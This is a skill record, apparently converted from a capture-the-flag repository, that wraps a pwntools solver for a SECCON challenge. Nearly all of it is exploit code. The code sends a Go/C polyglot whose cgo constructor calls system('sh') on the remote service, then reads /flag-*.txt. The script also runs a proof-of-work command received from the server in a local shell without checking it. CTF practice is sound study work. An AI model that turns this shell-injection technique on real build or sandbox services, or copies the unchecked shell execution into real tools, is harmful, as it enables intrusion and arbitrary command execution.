---
id: script-solver-669d88
name: solver (142bee)
description: include"main.go" define/**/func main(//\\ PoW Exploit
category: misc
triggers: [solver, miscellaneous]
tools: [pwntools]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-my-ctf-challenges-17198b6c6c0e
source_type: script
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# solver

> Converted from a script record. **Reference only:** this is
> challenge-specific exploit or analysis code. Keep `auto: false`
> and `trusted: false` unless it is reviewed and tested against a
> fixture.

**Source:** `jesusgavancho-my-ctf-challenges-17198b6c6c0e.json` (`TECH-720F286C0B3A10D1`)
**Source validation:** `imported`

## When to use

- solver
- miscellaneous

## Steps

### 1. Review the documented script

include"main.go" define/**/func main(//\\ PoW Exploit

**Expected:** The script's inputs and assumptions match the target.

### 2. solver

Run the documented solver script with challenge-specific values.

```python
import pwn
import os
import subprocess
import time

pwn.context.log_level = "debug"

code = """
//\\
package main
/*#define main
#include"main.go"
__attribute__ func func constructor))f func)<%system func"sh");}*///\\
import "C"//\\
/*
#define/**/func main(//\\
){}
""".strip()
print(f"len: {len(code)}")  # 165

io = pwn.remote(
    os.getenv("SECCON_HOST", "localhost"),
    os.getenv("SECCON_PORT", "5000"),
)

# PoW
pow_cmd = io.recvuntil(b"solution: ").decode().splitlines()[1]
io.sendline(subprocess.run(pow_cmd, shell=True, capture_output=True).stdout)

# Exploit
io.recvuntil(b":")
for line in code.splitlines():
    io.sendline(line.encode())
io.sendline(b"__EOF__")
time.sleep(1)

io.sendline(b"cat /flag-*.txt")
io.sendline(b"exit")

print(io.recvuntil(b"Executed").decode().strip())
```

**Expected:** The script produces the documented output or exploit result.

## Placeholders to review

`SECCON_HOST`, `SECCON_PORT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
